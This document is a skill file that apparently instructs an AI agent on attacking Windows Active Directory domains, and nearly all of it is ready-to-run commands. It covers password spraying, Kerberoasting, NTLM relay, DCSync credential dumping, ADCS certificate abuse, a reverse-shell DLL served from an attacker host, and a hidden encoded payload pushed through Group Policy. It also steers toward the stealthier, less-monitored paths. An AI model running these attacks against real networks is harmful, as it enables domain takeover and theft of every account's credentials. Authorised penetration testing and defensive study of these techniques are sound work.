---
name: active-directory
description: Active Directory attack chain — enumeration, Kerberoasting, AS-REP roasting, BloodHound, ACL abuse, delegation abuse, NTLM relay, GPP, PrintNightmare. Load for AD / domain post-exploitation.
---
# SKILL: active-directory
SCOPE: AD enumeration → Kerberoasting → AS-REP roasting → BloodHound → ACL abuse
       → delegation abuse → NTLM relay → GPP → PrintNightmare → DCSync.
Load this skill when a Windows domain is confirmed and credentials (even low-priv) exist.

## TOOL AVAILABILITY IN THIS CONTAINER
AVAILABLE (use directly):
  netexec, bloodhound-python, ldapdomaindump, hashcat, hydra
  GetUserSPNs.py, GetNPUsers.py, secretsdump.py, ntlmrelayx.py, dacledit.py
  getST.py, getTGT.py, rbcd.py, psexec.py, wmiexec.py, smbexec.py
  dcomexec.py, addcomputer.py, dpapi.py, findDelegation.py, owneredit.py
  Get-GPPPassword.py, ticketer.py, lookupsid.py, exchanger.py
  certipy-ad (certipy), pywhisker, chisel, ligolo-proxy, socat, ncat
  dnsx, gau

FALLBACK only if binary is missing at runtime:
  certipy  → netexec -M adcs (enumeration only, no ESC exploitation)
  pywhisker → netexec --shadow-credentials
  chisel    → ssh -D 1080 (SOCKS through SSH; cannot cross strict firewalls)
  john      → hashcat (same hash formats, GPU-accelerated)

---
## PHASE 0 — SITUATIONAL AWARENESS

  # Identify domain controller
  nmap -p 88,389,445,3268 --open {{NETWORK_RANGE}}   # DC has Kerberos + LDAP + SMB + GlobalCatalog
  nslookup -type=SRV _ldap._tcp.{{DOMAIN}}
  
  # Domain info via RPC (null session or credentialed)
  rpcclient -U '' -N {{DC_IP}} -c "enumdomusers" 2>/dev/null
  enum4linux-ng -A {{DC_IP}} -u {{USER}} -p {{PASS}}
  
  # LDAP query — dump domain info
  ldapsearch -H ldap://{{DC_IP}} -b "DC={{DOM1}},DC={{DOM2}}" \
    -D "{{DOMAIN}}\\{{USER}}" -w {{PASS}} "(objectClass=user)" cn sAMAccountName memberOf

---
## PHASE 1 — CREDENTIAL ATTACKS (no foothold needed)

### Password Policy (READ BEFORE ANY SPRAY)
  netexec smb {{DC_IP}} -u '' -p '' --pass-pol
  netexec smb {{DC_IP}} -u {{USER}} -p {{PASS}} --pass-pol

### Password Spray (ONE password, many users)
  netexec smb {{DC_IP}} -u users.txt -p 'Password1' --continue-on-success --no-bruteforce
  netexec smb {{DC_IP}} -u users.txt -p 'WelcomeQ1!' --continue-on-success --no-bruteforce

### Kerberoasting (SPN → hash → crack offline)
  GetUserSPNs.py {{DOMAIN}}/{{USER}}:{{PASS}} -dc-ip {{DC_IP}} -request \
    -outputfile /tmp/kerb.hash
  hashcat -a 0 -m 13100 /tmp/kerb.hash /usr/share/wordlists/rockyou.txt --force

### AS-REP Roasting (accounts with no preauth)
  GetNPUsers.py {{DOMAIN}}/ -usersfile /tmp/users.txt -dc-ip {{DC_IP}} \
    -format hashcat -outputfile /tmp/asrep.hash
  hashcat -a 0 -m 18200 /tmp/asrep.hash /usr/share/wordlists/rockyou.txt --force

### LDAP Anonymous/NTLM enum
  # Check if anonymous bind works:
  ldapsearch -H ldap://{{DC_IP}} -x -b "DC={{DOM1}},DC={{DOM2}}" "(objectClass=*)" | head -40

---
## PHASE 2 — BLOODHOUND (requires creds)

  bloodhound-python -u {{USER}} -p {{PASS}} -d {{DOMAIN}} -ns {{DC_IP}} \
    -c All --zip -o /tmp/bh-data/

  # Key queries in BloodHound:
  # "Shortest Paths to Domain Admins"
  # "Find Principals with DCSync Rights"
  # "Find Kerberoastable Users with High Value Targets"
  # "Shortest Paths from Owned Principals"

---
## PHASE 3 — ACL / DELEGATION ABUSE

### GenericAll / GenericWrite → Password Reset
  # If you have GenericAll on a user:
  net user {{TARGET_USER}} NewPass123! /domain
  # Or via PowerView (if on Windows):
  Set-ADAccountPassword -Identity {{TARGET_USER}} -Reset -NewPassword (ConvertTo-SecureString "NewPass123!" -AsPlainText -Force)

### WriteDACL → Grant DCSync
  # If you have WriteDACL on domain object:
  dacledit.py {{DOMAIN}}/{{USER}}:{{PASS}} -dc-ip {{DC_IP}} \
    -action write -rights DCSync -target-dn "DC={{DOM1}},DC={{DOM2}}" \
    -principal {{USER}}

### Unconstrained Delegation
  # Find computers with unconstrained delegation:
  GetUserSPNs.py {{DOMAIN}}/{{USER}}:{{PASS}} -dc-ip {{DC_IP}} -request 2>/dev/null | \
    grep -i "unconstrained"
  # If DC connects to delegated machine → Printer Bug to capture DC TGT
  dfscoerce.py  # [printerbug not installed; dfscoerce.py is alternative] {{DOMAIN}}/{{USER}}:{{PASS}} {{DC_IP}} {{ATTACKER_IP}}
  # Capture with Rubeus monitor or ntlmrelayx.py  # [alt: krbrelayx not installed]

### Constrained Delegation
  # S4U2Proxy → impersonate admin to allowed service
  getST.py {{DOMAIN}}/{{SVC_USER}}:{{SVC_PASS}} -spn cifs/{{TARGET_HOST}} \
    -impersonate administrator -dc-ip {{DC_IP}}

### Resource-Based Constrained Delegation (RBCD)
  # If you have write to msDS-AllowedToActOnBehalfOfOtherIdentity:
  rbcd.py -action write -delegate-to {{TARGET_COMPUTER}}$ -delegate-from {{ATTACKER_MACHINE}}$ \
    {{DOMAIN}}/{{USER}}:{{PASS}} -dc-ip {{DC_IP}}
  getST.py -spn cifs/{{TARGET_HOST}} -impersonate administrator \
    {{DOMAIN}}/{{ATTACKER_MACHINE}}$:{{MACHINE_PASS}} -dc-ip {{DC_IP}}

---
## PHASE 4 — NTLM RELAY

  # Identify targets where SMB signing is disabled:
  netexec smb {{NETWORK_RANGE}} --gen-relay-list /tmp/relay_targets.txt

  # Start relay (requires Responder poisoning first):
  ntlmrelayx.py -tf /tmp/relay_targets.txt -smb2support -l /tmp/loot/
  # Run Responder (on a different interface):
  responder -I {{INTERFACE}} -rdwv

  # Relay to LDAP (if AD CS present → certificate theft):
  ntlmrelayx.py -tf {{DC_IP}} -smb2support --adcs --template "User"

---
## PHASE 5 — GPP PASSWORDS

  netexec smb {{DC_IP}} -u {{USER}} -p {{PASS}} -M gpp_password
  # Manual:
  smbclient //{{DC_IP}}/SYSVOL -U {{DOMAIN}}\\{{USER}}%{{PASS}}
  find / -name "Groups.xml" 2>/dev/null
  gpp-decrypt <cpassword_value>

---
## PHASE 6 — DCSYNC (DA required — proof = krbtgt hash, DO NOT rotate)

  secretsdump.py {{DOMAIN}}/{{DA_USER}}:{{DA_PASS}}@{{DC_IP}} -just-dc -outputfile /tmp/ntds_dump
  # Extract hashes:
  grep ":::" /tmp/ntds_dump.ntds | head -20

  # Pass-the-Hash with DA hash:
  evil-winrm -i {{DC_IP}} -u administrator -H {{NTLM_HASH}}

---
## CRITICAL RULES
- Read lockout policy before ANY password operation.
- Document every found credential in CREDS[].
- DCSync = DA REQUIRED — do not attempt with lower privileges.
- Never rotate krbtgt (destructive — breaks domain authentication).
- All commands via MCP: batitong_execute_command(command="bash -lc '...'")

---
## ADVANCED AD ATTACK CHAINS

### DNSAdmins → SYSTEM (Domain Controller)
  # Requires: membership in DNSAdmins group (or write to DNS server object)
  # Check group membership:
  whoami /groups | findstr DnsAdmins
  Get-ADGroupMember -Identity DnsAdmins

  # 1. Create malicious DLL (reverse shell):
  msfvenom -p windows/x64/shell_reverse_tcp LHOST={{LHOST}} LPORT=4444 -f dll -o plugin.dll

  # 2. Host DLL via impacket SMB server:
  smbserver.py share . -smb2support

  # 3. Register DLL via dnscmd:
  dnscmd.exe {{DC_HOSTNAME}} /config /serverlevelplugindll \\{{LHOST}}\share\plugin.dll

  # 4. Start listener and restart DNS service:
  nc -nlvp 4444
  sc.exe stop dns && sc.exe start dns
  # Result: SYSTEM shell from DNS service restart

### Exchange Windows Permissions → DCSync
  # Requires: Exchange Windows Permissions group membership (or Account Operators → add to ExWP)
  # Exchange Windows Permissions group has WriteDACL on domain object → DCSync

  # 1. Add user to Exchange Windows Permissions:
  net group "Exchange Windows Permissions" {{USER}} /add /domain
  Add-ADGroupMember -Identity "Exchange Windows Permissions" -Members {{USER}}

  # 2. NTLM relay to LDAP (grant DCSync rights):
  ntlmrelayx.py -t ldap://{{DC_IP}} --escalate-user {{USER}}

  # 3. Trigger NTLM auth from Exchange server:
  python3 privexchange.py -ah {{LHOST}} {{EXCHANGE_IP}} -u {{USER}} -p {{PASS}} -d {{DOMAIN}}

  # 4. DCSync after WriteDACL grants DS-Replication:
  secretsdump.py {{DOMAIN}}/{{USER}}:{{PASS}}@{{DC_IP}} -just-dc

### Shadow Credentials → NTLM Hash Without Password
  # Requires: GenericWrite/GenericAll on target object OR WriteMSDS-KeyCredentialLink
  # Works on Windows Server 2016+ with PKINIT enabled

  # 1. Add shadow credential to target account:
  pywhisker -d {{DOMAIN}} -u {{OWN_USER}} -p {{OWN_PASS}} --target {{TARGET_USER}} \
    --action add --filename shadow_cred
  # Fallback (if pywhisker not in PATH): netexec ldap {{DC_IP}} -u {{OWN_USER}} -p {{OWN_PASS}} --shadow-credentials --shadow-target {{TARGET_USER}}

  # 2. Request TGT via PKINIT using the certificate:
  python3 -m gettgtpkinit {{DOMAIN}}/{{TARGET_USER}} -cert-pfx shadow_cred.pfx \
    -pfx-pass {{CERT_PASS}} shadow_{{TARGET_USER}}.ccache

  # 3. Get NTLM hash from TGT:
  python3 -m getnthash {{DOMAIN}}/{{TARGET_USER}} -key {{KEY}} -dc-ip {{DC_IP}}
  # Then PTH: psexec.py -hashes :{{NTLM_HASH}} {{DOMAIN}}/{{USER}}@{{TARGET_IP}}

### ADCS (Active Directory Certificate Services) — ESC1-ESC8 Attacks
  # Enumerate ADCS and find vulnerable templates:
  certipy find -u {{USER}}@{{DOMAIN}} -p {{PASS}} -dc-ip {{DC_IP}} -stdout
  # Fallback enumeration: netexec ldap {{DC_IP}} -u {{USER}} -p {{PASS}} -d {{DOMAIN}} -M adcs

  # ESC1: Template allows enrollee to specify SAN (Subject Alternative Name):
  certipy req -u {{USER}}@{{DOMAIN}} -p {{PASS}} -ca {{CA_NAME}} -template {{TEMPLATE}} \
    -upn administrator@{{DOMAIN}} -dc-ip {{DC_IP}}
  certipy auth -pfx administrator.pfx -dc-ip {{DC_IP}}  # get TGT as DA

  # ESC4: WritePKIEnrollmentFlag → modify template to enable ESC1:
  certipy template -u {{USER}}@{{DOMAIN}} -p {{PASS}} -template {{TEMPLATE}} -save-old
  certipy req -u {{USER}}@{{DOMAIN}} -p {{PASS}} -ca {{CA_NAME}} -template {{TEMPLATE}} \
    -upn administrator@{{DOMAIN}}

  # ESC8: NTLM relay to AD CS HTTP enrollment endpoint:
  certipy relay -target http://{{ADCS_HOST}}/certsrv/certfnsh.asp -template {{TEMPLATE}}
  # Combine with Responder / dfscoerce.py to coerce DC authentication

  IMPACT: Domain Admin via certificate-based auth (Pass-the-Certificate)

### GPO Abuse (Insecure GPO Permissions)
  # Find GPOs you have write access to:
  Get-GPPermissions -All | Where-Object {$_.Permission -eq "GpoEdit"}
  Import-Module PowerSploit; Find-GPOLocation  # finds users/computers affected

  # Create immediate task in GPO (executes on affected machines within minutes):
  Import-Module PowerSploit
  New-GPOImmediateTask -TaskName "WindowsUpdate" -GPODisplayName {{GPO_NAME}} \
    -CommandArguments '-NoP -NonI -W Hidden -Enc {{BASE64_PAYLOAD}}' -Force

  # Cleanup after execution:
  New-GPOImmediateTask -Remove -Force -GPODisplayName {{GPO_NAME}}

### ACL Abuse: WriteDACL → DCSync
  # If you have WriteDACL on domain object:
  # Use PowerView to grant DCSync rights to controlled user:
  Add-ObjectACL -PrincipalIdentity {{USER}} -Rights DCSync
  # or:
  $user = Get-DomainUser {{USER}}
  Add-DomainObjectAcl -TargetIdentity "DC={{DOMAIN}},DC=local" -PrincipalIdentity {{USER}} \
    -Rights DCSync

  # Then DCSync:
  secretsdump.py {{DOMAIN}}/{{USER}}:{{PASS}}@{{DC_IP}} -just-dc-user Administrator

### GPP Credentials (SYSVOL)
  # Find cached credentials in Group Policy Preferences:
  # 1. Via impacket (from Kali, no domain join needed):
  Get-GPPPassword.py {{DOMAIN}}/{{USER}}:{{PASS}}@{{DC_IP}}

  # 2. Manual SYSVOL search:
  smbclient //{{DC_IP}}/SYSVOL -N -c "recurse; ls"
  grep -r "cpassword" /tmp/sysvol_mount/

  # 3. Decrypt cpassword (MS published AES key!):
  python3 gpp-decrypt.py {{CPASSWORD}}
  # or: gpp-decrypt {{CPASSWORD}}

### LLMNR/NBT-NS Poisoning → Credential Capture
  # On same network segment — respond to broadcast name resolution queries
  # Works when user tries to access non-existent share (typo, script, etc.)

  # Start Responder (capture NTLMv2 hashes):
  responder -I {{INTERFACE}} -rdw
  # Wait for hashes to appear in /usr/share/responder/logs/

  # Crack captured NTLMv2 hashes:
  hashcat -m 5600 {{HASH_FILE}} /usr/share/wordlists/rockyou.txt

  # OR relay to SMB/LDAP (if SMB signing disabled):
  ntlmrelayx.py -tf targets.txt -smb2support -i  # interactive SMB shell

  PREREQUISITE CHECK (SMB signing):
  nmap --script smb2-security-mode -p 445 {{SUBNET}}
  # signing:required = relay won't work; signing:not required = relay works

### AD Recycle Bin — Password Recovery from Deleted Objects
  # Deleted users may retain attribute data (including legacy passwords):
  # Check if Recycle Bin feature enabled:
  Get-ADOptionalFeature -Filter * | Where-Object Name -eq "Recycle Bin Feature"

  # List deleted objects:
  Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects -Properties *

  # Look for legacy passwords (cascadeLegacyPwd — CascadeHTB pattern):
  Get-ADObject -Filter {isDeleted -eq $true} -IncludeDeletedObjects -Properties * | \
    Select-Object Name, cascadeLegacyPwd, ms-mcs-admpwd

  # Restore deleted user:
  Restore-ADObject -Identity {{GUID}}

---
## ROUTING
  Privesc needed on Windows host  → privilege-escalation/SKILL.md
  Creds obtained → lateral movement → post-exploitation/SKILL.md
  EDR/AV on target host          → opsec-stealth/SKILL.md
  DA achieved → document + stop   → finding-qualification/SKILL.md
  ADCS found in environment       → run ESC1 check first (highest impact, stealthiest)
  DNSAdmins found                 → pursue before Kerberoasting (often less monitored)
